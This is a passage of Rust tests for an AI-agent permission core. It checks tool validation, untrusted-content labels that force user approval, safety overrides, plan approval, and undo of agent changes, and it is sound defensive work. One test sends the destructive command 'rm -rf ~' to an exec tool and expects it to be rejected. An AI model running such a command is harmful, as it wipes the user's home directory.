        // Arguments hors schéma, outil inconnu, chemin qui sort : invalide.
        let bad = call_tool(
            &mut core,
            task,
            "1.bad",
            "fs_move",
            json!({"from": "~/Downloads/a.pdf"}),
        );
        assert_eq!(bad["status"], "invalid");
        let exec = call_tool(
            &mut core,
            task,
            "1.exec",
            "exec",
            json!({"cmd": "rm -rf ~"}),
        );
        assert_eq!(exec["status"], "invalid");
        let up = call_tool(
            &mut core,
            task,
            "1.up",
            "fs_list",
            json!({"dir": "~/Downloads/../.."}),
        );
        assert_eq!(up["status"], "invalid");
        // Un op réutilisé pour autre chose.
        call_tool(
            &mut core,
            task,
            "1.l",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        let reuse = call_tool(
            &mut core,
            task,
            "1.l",
            "fs_list",
            json!({"dir": "~/Documents"}),
        );
        assert_eq!(reuse["status"], "invalid");
        // Un autre agent ne peut pas appeler d'outil pour cette tâche.
        let hello = Peer::Agent("org.hubio.hello".parse().unwrap());
        let r = core.handle_as(
            &hello,
            serde_json::from_value(json!({"method": "call_tool", "params": {"task": task, "op": "x", "name": "fs_list", "arguments": {"dir": "~/Downloads"}}})).unwrap(),
        );
        assert!(!r.ok);
        // En pause : refus temporaire, non enregistré ; le même op repart ensuite.
        run(
            &mut core,
            &Peer::User,
            json!({"method": "pause_task", "params": {"task": task}}),
        );
        let paused = call_tool(
            &mut core,
            task,
            "2.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(paused["status"], "denied");
        assert_eq!(paused["request"], 0);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resume_task", "params": {"task": task}}),
        );
        let resumed = call_tool(
            &mut core,
            task,
            "2.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(resumed["status"], "done");
    }

    #[test]
    fn a_crash_during_a_write_is_handled() {
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);
        // L'utilisateur autorise les deux déplacements.
        let move_b = json!({"from": "~/Downloads/b.mp3", "to_dir": "~/Documents/PDF"});
        for (op, args) in [("1.move.a", move_a()), ("1.move.b", move_b.clone())] {
            let pending = call_tool(&mut core, task, op, "fs_move", args);
            run(
                &mut core,
                &Peer::User,
                json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
            );
        }

        // Le cœur « plante » après avoir lancé l'écriture de a, avant de la faire.
        let begin = |core: &mut Core, op: &str, args: Value| {
            core.begin(
                &sorter(),
                Request::CallTool {
                    component: None,
                    task,
                    op: op.into(),
                    name: "fs_move".into(),
                    arguments: args,
                    reason: String::new(),
                },
            )
        };
        let Step::RunTool(_lost) = begin(&mut core, "1.move.a", move_a()) else {
            panic!("exécution attendue")
        };
        // … et après avoir fait celle de b, avant de l'enregistrer.
        let Step::RunTool(ticket) = begin(&mut core, "1.move.b", move_b.clone()) else {
            panic!("exécution attendue")
        };
        assert!(matches!(ticket.run(), TicketOutcome::Ran(Ok(_))));
        drop(core);

        let mut core = open(&f);
        let a = call_tool(&mut core, task, "1.move.a", "fs_move", move_a());
        assert_eq!(a["status"], "indeterminate");
        assert!(f.home.join("Downloads/a.pdf").is_file());
        let b = call_tool(&mut core, task, "1.move.b", "fs_move", move_b);
        assert_eq!(b["status"], "done");
        assert!(f.home.join("Documents/PDF/b.mp3").is_file());
    }

    fn open_with(f: &Fixture, policy: &str) -> Core {
        let mut core = Core::new(Policy::from_toml(policy).unwrap(), AuditLog::in_memory());
        core.load_components(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../components"))
            .unwrap();
        core.set_home(&f.home).unwrap();
        core.open_state(&f.state, DEFAULT_RETENTION).unwrap();
        core
    }

    /// L'utilisateur a tout autorisé pour le rangement : sans étiquette, le
    /// déplacement passe sans demande.
    const ALLOW_SORTING: &str = r#"
        [[rule]]
        capability = "fs:~/Downloads:move"
        decision = "allow"
        [[rule]]
        capability = "fs:~/Documents:write"
        decision = "allow"
        # Pour le test : Downloads n'est pas « non fiable » par défaut.
        [[label]]
        scope = "fs:~/Downloads/sur"
        remove = ["untrusted"]
    "#;

    #[test]
    fn untrusted_content_turns_allowed_writes_into_asks() {
        let f = fixture();
        std::fs::create_dir_all(f.home.join("Downloads/sur")).unwrap();
        std::fs::write(f.home.join("Downloads/sur/c.txt"), "c").unwrap();
        let mut core = open_with(&f, ALLOW_SORTING);
        let task = new_task(&mut core);

        // Ce qui vient d'un dossier fiable : la règle s'applique.
        let moved = call_tool(
            &mut core,
            task,
            "1.move.c",
            "fs_move",
            json!({"from": "~/Downloads/sur/c.txt", "to_dir": "~/Documents/Txt"}),
        );
        assert_eq!(moved["status"], "done");
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["labels"], json!({"private": true}));

        // Lister ~/Downloads : la tâche devient non fiable.
        let listed = call_tool(
            &mut core,
            task,
            "2.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(
            listed["output"]["labels"],
            json!({"private": true, "untrusted": true})
        );
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["labels"], json!({"private": true, "untrusted": true}));
        assert_eq!(t["untrusted_from"], "~/Downloads");

        // La même règle « allow » ne suffit plus : il faut l'utilisateur, et
        // la demande dit pourquoi.
        let pending = call_tool(&mut core, task, "3.move.a", "fs_move", move_a());
        assert_eq!(pending["status"], "pending");
        assert!(
            pending["reason"]
                .as_str()
                .unwrap()
                .contains("untrusted content: ~/Downloads"),
            "{pending}"
        );

        // « Pour cette tâche » ne lève pas non plus le durcissement.
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": pending["request"], "approve": true, "scope": "for_task"}}),
        );
        assert_eq!(
            call_tool(&mut core, task, "3.move.a", "fs_move", move_a())["status"],
            "done"
        );
        let move_b = json!({"from": "~/Downloads/b.mp3", "to_dir": "~/Documents/Audio"});
        assert_eq!(
            call_tool(&mut core, task, "4.move.b", "fs_move", move_b.clone())["status"],
            "pending"
        );

        // Le fichier écrit hérite des étiquettes de la tâche, même après un
        // redémarrage (reconstruit depuis le journal).
        let stamped = Labels {
            private: true,
            untrusted: true,
        };
        assert_eq!(core.labels.of_path("~/Documents/PDF/a.pdf"), stamped);
        drop(core);
        let mut core = open_with(&f, ALLOW_SORTING);
        assert_eq!(core.labels.of_path("~/Documents/PDF/a.pdf"), stamped);
        assert_eq!(
            core.labels.of_path("~/Documents/Txt/c.txt"),
            Labels {
                private: true,
                untrusted: false
            }
        );

        // Un agent ne peut pas lever une étiquette.
        let r = core.handle_as(
            &sorter(),
            serde_json::from_value(json!({"method": "relabel_task", "params": {"task": task, "remove": {"untrusted": true}, "reason": "moi"}})).unwrap(),
        );
        assert!(!r.ok);
        // L'utilisateur, si, avec une raison ; c'est journalisé et audité.
        let t = run(
            &mut core,
            &Peer::User,
            json!({"method": "relabel_task", "params": {"task": task, "remove": {"untrusted": true}, "reason": "j'ai vérifié ces fichiers"}}),
        );
        assert_eq!(t["labels"], json!({"private": true}));
        assert!(t.get("untrusted_from").is_none());
        let audit = run(
            &mut core,
            &Peer::User,
            json!({"method": "audit_tail", "params": {"limit": 50}}),
        );
        assert!(audit.to_string().contains("label_removed"));
        drop(core);
        let mut core = open_with(&f, ALLOW_SORTING);
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["labels"], json!({"private": true}));
        assert_eq!(
            call_tool(&mut core, task, "5.move.b", "fs_move", move_b)["status"],
            "done"
        );
        // Toucher de nouveau ~/Downloads remet l'étiquette.
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["labels"], json!({"private": true, "untrusted": true}));
    }

    /// L'arborescence de la racine, pour comparer avant et après.
    fn tree(root: &Path) -> Vec<String> {
        fn walk(root: &Path, dir: &Path, out: &mut Vec<String>) {
            for e in std::fs::read_dir(dir).unwrap() {
                let p = e.unwrap().path();
                let rel = p.strip_prefix(root).unwrap().display().to_string();
                if p.is_dir() {
                    walk(root, &p, out);
                } else {
                    out.push(format!("{rel}={}", std::fs::read_to_string(&p).unwrap()));
                }
            }
        }
        let mut out = Vec::new();
        walk(root, root, &mut out);
        out.sort();
        out
    }

    /// Settings › Safety : un plan approuvé lève ce que le contenu non
    /// fiable ferait demander, jamais un refus réglé par l'utilisateur.
    #[test]
    fn an_approved_plan_never_lifts_a_safety_deny() {
        let f = fixture();
        let mut core = open(&f);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "set_safety", "params": {"overrides": {"untrusted.write": "deny"}}}),
        );
        let task = new_task(&mut core);
        call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        let step = json!({"from": "~/Downloads/a.pdf", "to_dir": "~/Documents/PDF"});
        let plan = json!({"summary": "Ranger", "steps": [{"tool": "fs_move", "arguments": step}]});
        let pending = call_tool(&mut core, task, "2.plan", "plan_propose", plan.clone());
        if pending["status"] == "pending" {
            run(
                &mut core,
                &Peer::User,
                json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
            );
            call_tool(&mut core, task, "2.plan", "plan_propose", plan);
        }
        let r = call_tool(&mut core, task, "3.move", "fs_move", step);
        assert_eq!(r["status"], "denied", "{r}");
        assert!(
            r["reason"].as_str().unwrap().contains("untrusted.write"),
            "{r}"
        );
        assert!(f.home.join("Downloads/a.pdf").exists());
    }

    /// Un plan approuvé ne lève que la case non fiable à « ask » : toutes
    /// les étiquettes restent (pas de retrait de `untrusted` avant de
    /// durcir), et la règle 3 ne cède pas quand son refus est un choix de
    /// l'utilisateur (Strict, ou case réglée à la main).
    #[test]
    fn an_approved_plan_lifts_only_an_ask() {
        use crate::safety::{Choice, Profile, Safety};
        let f = fixture();
        let mut core = open(&f);
        let id = new_task(&mut core);
        let manifest = Manifest::from_toml(
            r#"
            id = "org.example.cleaner"
            name = "Cleaner"
            version = "0.1.0"
            kind = "agent"
            entry = "AGENTS.md"
            capabilities = ["fs:~:*", "net:*:*"]
            "#,
        )
        .unwrap();
        let mut t = core.task(id).unwrap().clone();
        t.labels = Labels {
            private: true,
            untrusted: true,
        };
        let plan = |before_untrusted| ApprovedPlan {
            summary: String::new(),
            steps: Vec::new(),
            used: Vec::new(),
            before_untrusted,
        };
        let judge = |safety: Safety, cap: &str, before: bool| {
            let policy = Policy {
                safety,
                ..Policy::default()
            };
            Core::evaluate_planned(&policy, &manifest, &t, &plan(before), &cap.parse().unwrap())
                .decision
        };
        let mut allow_delete = Safety::default();
        allow_delete
            .overrides
            .insert("base.delete".into(), Choice::Allow);
        // Écrire : la case non fiable est à « ask », le plan la lève.
        assert_eq!(
            judge(Safety::default(), "fs:~/Documents/x:write", false),
            Decision::Allow
        );
        // Supprimer : rule 3 cède pour un plan approuvé avant le contenu
        // non fiable (Balanced), pas après.
        assert_eq!(
            judge(allow_delete.clone(), "fs:~/Downloads/x:delete", true),
            Decision::Allow
        );
        assert_eq!(
            judge(allow_delete.clone(), "fs:~/Downloads/x:delete", false),
            Decision::Deny
        );
        // Strict, ou refus réglé à la main : jamais.
        let mut strict = allow_delete.clone();
        strict.profile = Profile::Strict;
        assert_eq!(
            judge(strict, "fs:~/Downloads/x:delete", true),
            Decision::Deny
        );
        let mut by_hand = allow_delete.clone();
        by_hand.profile = Profile::Open;
        by_hand.lift_red = true;
        by_hand
            .overrides
            .insert("untrusted.destructive".into(), Choice::Deny);
        assert_eq!(
            judge(by_hand, "fs:~/Downloads/x:delete", true),
            Decision::Deny
        );
        // Les sorties de la machine d'une tâche privée et non fiable : jamais.
        let mut net = Safety::default();
        net.overrides.insert("base.network".into(), Choice::Allow);
        assert_eq!(judge(net, "net:example.org:send", true), Decision::Deny);
    }

    /// « Always » sur une carte : une exception pour cet agent et ces
    /// capabilities exactes, gardée dans settings.json, visible et
    /// retirable dans Settings › Safety. Jamais sur une carte posée par une
    /// étiquette.
    #[test]
    fn always_adds_an_exception_but_never_on_a_label_card() {
        let f = fixture();
        let mut core = open_settings(&f);
        // Une tâche sans étiquette : la carte vient de base.write.
        let task = new_task(&mut core);
        let pending = call_tool(&mut core, task, "1.move", "fs_move", move_a());
        assert_eq!(pending["status"], "pending");
        let listed = run(&mut core, &Peer::User, json!({"method": "list_pending"}));
        assert_eq!(listed[0]["label_card"], false);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": pending["request"], "decision": "always"}}),
        );
        let done = call_tool(&mut core, task, "1.move", "fs_move", move_a());
        assert_eq!(done["status"], "done", "{done}");
        let safety = run(&mut core, &Peer::User, json!({"method": "get_safety"}));
        let mine: Vec<_> = safety["rules"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|r| r["origin"] == "settings")
            .collect();
        assert_eq!(mine.len(), 2, "{safety}");
        assert!(
            mine.iter()
                .all(|r| r["agent"] == "org.hubio.file-sorter" && r["decision"] == "allow")
        );

        // Une autre tâche, même action : sans demander, même après un
        // redémarrage.
        std::fs::write(f.home.join("Downloads/a.pdf"), "a").unwrap();
        drop(core);
        let mut core = open_settings(&f);
        let task = new_task(&mut core);
        let done = call_tool(&mut core, task, "1.move", "fs_move", move_a());
        assert_eq!(done["status"], "done", "{done}");

        // Un agent changé ou supprimé perd ses exceptions.
        core.purge_hub_grants("user", &"org.hubio.file-sorter".parse().unwrap())
            .unwrap();
        let safety = run(&mut core, &Peer::User, json!({"method": "get_safety"}));
        assert!(
            !safety["rules"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r["origin"] == "settings"),
            "{safety}"
        );
        // Une exception ne rend pas silencieux ce que le cœur redemande.
        let r = core.handle_as(
            &Peer::User,
            serde_json::from_value(json!({"method": "set_safety", "params": {"rules": [{"capability": "hub:*:attach", "decision": "allow"}]}})).unwrap(),
        );
        assert!(!r.ok);

        // Retirée depuis la liste : on redemande.
        run(
            &mut core,
            &Peer::User,
            json!({"method": "set_safety", "params": {"rules": []}}),
        );
        std::fs::remove_file(f.home.join("Documents/PDF/a.pdf")).unwrap();
        std::fs::write(f.home.join("Downloads/a.pdf"), "a").unwrap();
        let task = new_task(&mut core);
        let again = call_tool(&mut core, task, "1.move", "fs_move", move_a());
        assert_eq!(again["status"], "pending");

        // Une tâche qui a lu ~/Downloads : la carte vient de l'étiquette.
        let task = new_task(&mut core);
        call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        let pending = call_tool(&mut core, task, "2.move", "fs_move", move_a());
        assert_eq!(pending["status"], "pending");
        let listed = run(&mut core, &Peer::User, json!({"method": "list_pending"}));
        let card = listed
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["request"] == pending["request"])
            .unwrap();
        assert_eq!(card["label_card"], true);
        let r = core.handle_as(
            &Peer::User,
            serde_json::from_value(json!({"method": "resolve", "params": {"request": pending["request"], "decision": "always"}})).unwrap(),
        );
        assert!(!r.ok);
        assert!(r.error.unwrap().contains("labels"));
        // Un agent ne règle rien.
        let r = core.handle_as(
            &sorter(),
            serde_json::from_value(json!({"method": "set_safety", "params": {"rules": []}}))
                .unwrap(),
        );
        assert!(!r.ok);
    }

    /// Sources d'étiquettes dans Settings › Safety : dossier par dossier,
    /// retirer `untrusted` est rouge (confirmation), et l'étiquette ne
    /// marque plus la tâche.
    #[test]
    fn label_sources_are_set_folder_by_folder() {
        let f = fixture();
        let mut core = open_settings(&f);
        let whole = core.handle_as(
            &Peer::User,
            serde_json::from_value(json!({"method": "set_safety", "params": {"labels": [{"scope": "fs:~", "remove": ["private"]}]}})).unwrap(),
        );
        assert!(!whole.ok);
        for scope in ["fs:~/", "fs:~//", "fs:~/./"] {
            let r = core.handle_as(
                &Peer::User,
                serde_json::from_value(json!({"method": "set_safety", "params": {"labels": [{"scope": scope, "remove": ["private"]}]}})).unwrap(),
            );
            assert!(!r.ok, "{scope}");
        }
        let lift = json!({"labels": [{"scope": "fs:~/Downloads", "remove": ["untrusted"]}]});
        let r = run(
            &mut core,
            &Peer::User,
            json!({"method": "set_safety", "params": lift.clone()}),
        );
        assert_eq!(r["needs_confirmation"][0]["id"], "label:~/Downloads", "{r}");
        let mut confirmed = lift.clone();
        confirmed["confirm_red"] = json!(true);
        let r = run(
            &mut core,
            &Peer::User,
            json!({"method": "set_safety", "params": confirmed}),
        );
        let downloads = r["label_sources"]
            .as_array()
            .unwrap()
            .iter()
            .find(|l| l["origin"] == "settings")
            .unwrap();
        assert_eq!(downloads["color"], "red");
        let task = new_task(&mut core);
        let listed = call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(listed["output"]["labels"], json!({"private": true}));
        // Gardé au redémarrage.
        drop(core);
        let mut core = open_settings(&f);
        let task = new_task(&mut core);
        let listed = call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );
        assert_eq!(listed["output"]["labels"], json!({"private": true}));
    }

    #[test]
    fn an_approved_plan_needs_one_approval_and_undo_restores_everything() {
        let f = fixture();
        for name in ["c.pdf", "d.pdf", "e.jpg", "g.png"] {
            std::fs::write(f.home.join("Downloads").join(name), name).unwrap();
        }
        let before = tree(&f.home);
        let mut core = open(&f);
        let task = new_task(&mut core);

        let tools = run(
            &mut core,
            &sorter(),
            json!({"method": "list_tools", "params": {"task": task}}),
        );
        assert!(tools.to_string().contains("plan_propose"));
        call_tool(
            &mut core,
            task,
            "1.list",
            "fs_list",
            json!({"dir": "~/Downloads"}),
        );

        // Six déplacements, un plan.
        let moves: Vec<Value> = [
            ("a.pdf", "PDF"),
            ("c.pdf", "PDF"),
            ("d.pdf", "PDF"),
            ("e.jpg", "Images"),
            ("g.png", "Images"),
            ("b.mp3", "Audio"),
        ]
        .iter()
        .map(|(file, dir)| json!({"from": format!("~/Downloads/{file}"), "to_dir": format!("~/Documents/{dir}")}))
        .collect();
        let plan = json!({
            "summary": "Ranger 6 fichiers",
            "steps": moves.iter().map(|m| json!({"tool": "fs_move", "arguments": m})).collect::<Vec<_>>(),
        });
        // Une étape invalide fait refuser tout le plan, avec son numéro.
        let bad = json!({"summary": "x", "steps": [{"tool": "fs_move", "arguments": moves[0]}, {"tool": "fs_write", "arguments": {"path": "~/x", "content": ""}}]});
        let invalid = call_tool(&mut core, task, "2.bad", "plan_propose", bad);
        assert_eq!(invalid["status"], "invalid");
        assert!(
            invalid["message"].as_str().unwrap().starts_with("step 2"),
            "{invalid}"
        );

        let pending = call_tool(&mut core, task, "2.plan", "plan_propose", plan.clone());
        assert_eq!(pending["status"], "pending");
        assert!(
            pending["reason"]
                .as_str()
                .unwrap()
                .contains("plan of 6 action(s): Ranger 6 fichiers")
        );
        let listed = run(&mut core, &Peer::User, json!({"method": "list_pending"}));
        assert_eq!(listed[0]["tool"], "plan_propose");
        assert_eq!(listed[0]["arguments"]["steps"].as_array().unwrap().len(), 6);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "resolve", "params": {"request": pending["request"], "approve": true}}),
        );
        let approved = call_tool(&mut core, task, "2.plan", "plan_propose", plan);
        assert_eq!(approved["status"], "done", "{approved}");

        // Les six passent sans demande, malgré l'étiquette « non fiable ».
        for (i, m) in moves.iter().enumerate() {
            let r = call_tool(&mut core, task, &format!("3.{i}"), "fs_move", m.clone());
            assert_eq!(r["status"], "done", "{r}");
        }
        assert!(
            run(&mut core, &Peer::User, json!({"method": "list_pending"}))
                .as_array()
                .unwrap()
                .is_empty()
        );
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(
            t["plan"]["used"],
            json!([true, true, true, true, true, true])
        );
        assert_eq!(t["labels"]["untrusted"], true);

        // Hors plan (ou une étape rejouée sous un autre op) : redemande.
        std::fs::write(f.home.join("Downloads/h.pdf"), "h").unwrap();
        let off = call_tool(
            &mut core,
            task,
            "4.off",
            "fs_move",
            json!({"from": "~/Downloads/h.pdf", "to_dir": "~/Documents/PDF"}),
        );
        assert_eq!(off["status"], "pending");
        std::fs::remove_file(f.home.join("Downloads/h.pdf")).unwrap();

        // Le plan survit à un redémarrage du cœur.
        drop(core);
        let mut core = open(&f);
        let t = &run(&mut core, &Peer::User, json!({"method": "list_tasks"}))[0];
        assert_eq!(t["plan"]["steps"].as_array().unwrap().len(), 6);

        // Annuler : il faut d'abord arrêter ou mettre en pause.
        let r = core.handle_as(
            &Peer::User,
            serde_json::from_value(json!({"method": "undo_task", "params": {"task": task}}))
                .unwrap(),
        );
        assert!(!r.ok);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "cancel_task", "params": {"task": task}}),
        );
        // Les changements du thread, puis un seul défait (le plus ancien).
        let changes = run(
            &mut core,
            &Peer::User,
            json!({"method": "list_changes", "params": {"thread": task}}),
        );
        let changes = changes.as_array().unwrap().clone();
        assert_eq!(changes.len(), 6, "{changes:?}");
        assert!(
            changes
                .iter()
                .all(|c| c["undone"] == false && c["tool"] == "fs_move")
        );
        let first = changes[0]["op"].as_str().unwrap().to_owned();
        let one = run(
            &mut core,
            &Peer::User,
            json!({"method": "undo_task", "params": {"task": task, "op": first}}),
        );
        assert_eq!(one.as_array().unwrap().len(), 1, "{one}");
        let changes = run(
            &mut core,
            &Peer::User,
            json!({"method": "list_changes", "params": {"thread": task}}),
        );
        assert_eq!(changes[0]["undone"], true);
        assert_eq!(changes[1]["undone"], false);
        // Une opération déjà défaite : refusée.
        let r = core.handle_as(
            &Peer::User,
            serde_json::from_value(
                json!({"method": "undo_task", "params": {"task": task, "op": first}}),
            )
            .unwrap(),
        );
        assert!(!r.ok);
        let undone = run(
            &mut core,
            &Peer::User,
            json!({"method": "undo_task", "params": {"task": task}}),
        );
        assert_eq!(undone.as_array().unwrap().len(), 5);
        // Restent les dossiers vides créés par les déplacements.
        assert_eq!(tree(&f.home), before);
        // Une seconde fois : rien à défaire.
        let again = run(
            &mut core,
            &Peer::User,
            json!({"method": "undo_task", "params": {"task": task}}),
        );
        assert!(again.as_array().unwrap().is_empty());
        let audit = run(
            &mut core,
            &Peer::User,
            json!({"method": "audit_tail", "params": {"limit": 100}}),
        );
        assert!(audit.to_string().contains("\"undo\""));
    }

    /// An agent that takes back its own work can't report it as done: the
    /// system says so under the report, for the user and for Hubio.
    #[test]
    fn work_taken_back_is_said_under_the_report() {
        let f = fixture();
        let mut core = open(&f);
        let general = Peer::Agent("org.hubio.general-agent".parse().unwrap());
        let task = |core: &mut Core| {
            run(
                core,
                &Peer::User,
                json!({"method": "create_task", "params": {"description": "Write a doc", "budget": 10, "agent": "org.hubio.general-agent"}}),
            )["id"]
                .as_u64()
                .unwrap()
        };
        let call = |core: &mut Core, task: u64, op: &str, name: &str, args: Value| {
            let request = json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "asked"}});
            let mut r = run(core, &general, request.clone());
            if r["status"] == "pending" {
                run(
                    core,
                    &Peer::User,
                    json!({"method": "resolve", "params": {"request": r["request"], "decision": "once"}}),
                );
                r = run(core, &general, request);
            }
            assert_eq!(r["status"], "done", "{r}");
            r["output"]["content"].as_str().unwrap().to_owned()
        };
        let report = |core: &mut Core, task: u64| {
            run(
                core,
                &general,
                json!({"method": "complete_task", "params": {"task": task, "summary": "I wrote the doc."}}),
            );
            core.completion(task).unwrap()
        };
        let write = |path: &str| json!({"path": path, "content": "# Lisbon"});

        let taken_back = task(&mut core);
        call(
            &mut core,
            taken_back,
            "w",
            "fs_write",
            write("~/Documents/Docs/A.md"),
        );
        let undone = call(
            &mut core,
            taken_back,
            "u",
            "changes_undo",
            json!({"changes": [format!("{taken_back}:w")]}),
        );
        assert!(undone.contains("NOT there any more"), "{undone}");
        let said = report(&mut core, taken_back);
        assert!(
            said.starts_with("I wrote the doc.\n\n*Added by the system"),
            "{said}"
        );
        assert!(said.contains("created ~/Documents/Docs/A.md"), "{said}");

        // Made again after: it is there, nothing to add.
        let again = task(&mut core);
        call(
            &mut core,
            again,
            "w",
            "fs_write",
            write("~/Documents/Docs/B.md"),
        );
        call(
            &mut core,
            again,
            "u",
            "changes_undo",
            json!({"changes": [format!("{again}:w")]}),
        );
        call(
            &mut core,
            again,
            "w2",
            "fs_write",
            write("~/Documents/Docs/B.md"),
        );
        assert_eq!(report(&mut core, again), "I wrote the doc.");
    }

    /// Hubio défait ce que ses threads et lui ont fait (« undo tout ») :
    /// le fichier, l'app, le hub. Il dit ce qui n'a pas pu l'être. Un
    /// thread ne défait que son propre travail ; une tâche non fiable
    /// demande avant de défaire ; un fichier modifié depuis reste en place.
    #[test]
    fn hubio_and_threads_undo_what_agents_did() {
        let f = fixture();
        let apps = tempfile::tempdir().unwrap();
        let mut core = open(&f);
        core.load_user_apps(apps.path()).unwrap();
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let general = Peer::Agent("org.hubio.general-agent".parse().unwrap());
        let builder = Peer::Agent("org.hubio.app-builder".parse().unwrap());
        let ask = |core: &mut Core, what: &str| {
            run(
                core,
                &Peer::User,
                json!({"method": "create_task", "params": {"description": what, "budget": 10, "agent": "org.hubio.assistant"}}),
            )["id"]
                .as_u64()
                .unwrap()
        };
        // Appelle un outil, en donnant l'accord s'il est demandé.
        let call = |core: &mut Core, peer: &Peer, task: u64, op: &str, name: &str, args: Value| {
            let req = json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "demande"}});
            let r = run(core, peer, req.clone());
            if r["status"] == "pending" {
                let request = r["request"].as_u64().unwrap();
                run(
                    core,
                    &Peer::User,
                    json!({"method": "resolve", "params": {"request": request, "decision": "once"}}),
                );
                return run(core, peer, req);
            }
            r
        };
        let content = |r: &Value| -> Value {
            assert_eq!(r["status"], "done", "{r}");
            serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap()
        };

        // La demande : un hub, une fiche (thread du généraliste), une app
        // (thread du créateur d'apps).
        let reply = ask(
            &mut core,
            "Un hub de maths, une fiche Riemann, une app de quiz",
        );
        content(&call(
            &mut core,
            &hubio,
            reply,
            "h",
            "hub_create",
            json!({"name": "Maths courses"}),
        ));
        let launch = |core: &mut Core, op: &str, agent: &str| {
            let args = json!({"agent": agent, "description": "travail", "hub": "maths-courses"});
            content(&call(core, &hubio, reply, op, DELEGATE_TOOL, args))["thread"]
                .as_u64()
                .unwrap()
        };
        let sheet = launch(&mut core, "d1", "org.hubio.general-agent");
        let quiz = launch(&mut core, "d2", "org.hubio.app-builder");
        let note = "~/Documents/Docs/Riemann.md";
        content(&call(
            &mut core,
            &general,
            sheet,
            "w",
            "fs_write",
            json!({"path": note, "content": "# Riemann"}),
        ));
        let draft = json!({"name": "Math Quiz", "description": "Quiz.", "capabilities": [],
                           "files": [{"path": "index.html", "content": "<p>quiz</p>"}]});
        let app = content(&call(&mut core, &builder, quiz, "a", "app_create", draft))["app"]
            .as_str()
            .unwrap()
            .to_owned();
        assert!(
            core.hub("maths-courses")
                .unwrap()
                .members
                .iter()
                .any(|m| m.target == app)
        );
        let complete = |core: &mut Core, peer: &Peer, task: u64| {
            run(
                core,
                peer,
                json!({"method": "complete_task", "params": {"task": task, "summary": "ok"}}),
            );
        };
        complete(&mut core, &general, sheet);
        complete(&mut core, &builder, quiz);
        complete(&mut core, &hubio, reply);

        // Un thread ne voit et ne défait que son propre travail.
        let follow = run(
            &mut core,
            &Peer::User,
            json!({"method": "write_to_thread", "params": {"thread": sheet, "text": "undo your note"}}),
        );
        let turn = follow["id"]
            .as_u64()
            .or(follow["task"].as_u64())
            .expect("suite du thread");
        let mine = content(&call(
            &mut core,
            &general,
            turn,
            "l",
            CHANGES_TOOL,
            json!({}),
        ));
        let listed = mine.to_string();
        assert!(listed.contains(&format!("{sheet}:w")), "{listed}");
        assert!(
            !listed.contains("Math Quiz") && !listed.contains("created the hub"),
            "{listed}"
        );
        let r = run(
            &mut core,
            &general,
            json!({"method": "call_tool", "params": {"task": turn, "op": "u", "name": UNDO_TOOL, "arguments": {"changes": [format!("{reply}:h")]}, "reason": "x"}}),
        );
        assert_eq!(r["status"], "invalid", "{r}");

        // Le fichier a été modifié par l'utilisateur : l'agent le laisse.
        std::thread::sleep(std::time::Duration::from_millis(10));
        let path = f.home.join("Documents/Docs/Riemann.md");
        std::fs::write(&path, "# Riemann, avec mes notes").unwrap();
        let later = std::time::SystemTime::now() + std::time::Duration::from_secs(60);
        std::fs::File::options()
            .write(true)
            .open(&path)
            .unwrap()
            .set_modified(later)
            .unwrap();
        complete(&mut core, &general, turn);

        // « undo tout » : Hubio liste, puis défait tout.
        let undo = ask(&mut core, "undo tout");
        let list = content(&call(&mut core, &hubio, undo, "l", CHANGES_TOOL, json!({})));
        let ids: Vec<String> = list["changes"]
            .as_array()
            .unwrap()
            .iter()
            .flat_map(|g| g["changes"].as_array().unwrap().clone())
            .map(|c| c["id"].as_str().unwrap().to_owned())
            .collect();
        for want in [
            format!("{reply}:h"),
            format!("{sheet}:w"),
            format!("{quiz}:a"),
        ] {
            assert!(ids.contains(&want), "{want} in {list}");
        }
        let done = content(&call(
            &mut core,
            &hubio,
            undo,
            "u",
            UNDO_TOOL,
            json!({"changes": ids}),
        ));
        // L'app et le hub sont partis ; la note modifiée est restée, et le
        // résultat le dit.
        assert!(
            !core
                .components
                .contains_key(&app.parse::<ComponentId>().unwrap()),
            "{done}"
        );
        assert!(core.hub("maths-courses").is_err(), "{done}");
        assert!(path.exists());
        let not = done["not_undone"].to_string();
        assert!(
            not.contains("Riemann.md") && not.contains("changed"),
            "{done}"
        );
        assert!(done["next"].as_str().unwrap().contains("NOT undone"));
        // Rien n'est défait deux fois.
        let again = content(&call(
            &mut core,
            &hubio,
            undo,
            "u2",
            UNDO_TOOL,
